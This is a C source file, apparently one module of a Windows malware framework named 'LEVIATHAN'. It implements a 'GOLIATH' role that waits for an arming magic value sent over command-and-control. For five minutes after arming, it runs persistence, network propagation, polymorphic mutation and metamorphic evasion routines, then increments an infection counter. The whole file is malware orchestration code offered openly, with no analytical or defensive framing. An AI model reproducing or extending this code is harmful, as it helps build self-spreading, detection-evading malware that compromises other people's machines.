/*
 * LEVIATHAN — GOLIATH (Tier 13, Special)
 * Heavy teardown role for hardened hosts. Sits idle on most ticks
 * until the operator sends the arming magic 0x474F4C49 ("GOLI") over
 * C2 — then for a 5-minute window runs the comprehensive sweep:
 *   devourer_run_all_vectors, persistence re-lay, full propagation,
 *   polymorphic engine NOP + mutation, evade metamorphic lift.
 *
 * Cost is zero when disarmed.
 */

#include "../include/roles.h"

extern void ad_nop_inserter(void);
extern void ad_mutation_engine(void);

static u64 g_goliath_last_run;
static u8  g_goliath_armed;

void lv_role_goliath(void) {
    u8 *cmd = NULL;
    u32 cmd_len = 0;
    if (lv_c2_recv(&cmd, &cmd_len) && cmd && cmd_len >= 4) {
        if (*(u32 *)cmd == 0x474F4C49) {       /* "GOLI" */
            g_goliath_armed = 1;
            g_goliath_last_run = GetTickCount64();
        }
        HeapFree(GetProcessHeap(), 0, cmd);
    }

    if (!g_goliath_armed) return;

    if (GetTickCount64() - g_goliath_last_run > 5 * 60 * 1000) {
        g_goliath_armed = 0;
        return;
    }

    lv_devourer_run_all_vectors();
    lv_persist_all();
    lv_propagation_run_all();
    ad_nop_inserter();
    ad_mutation_engine();
    lv_evade_metamorphic_run();

    InterlockedIncrement((volatile LONG *)&g_state.infection_count);
}
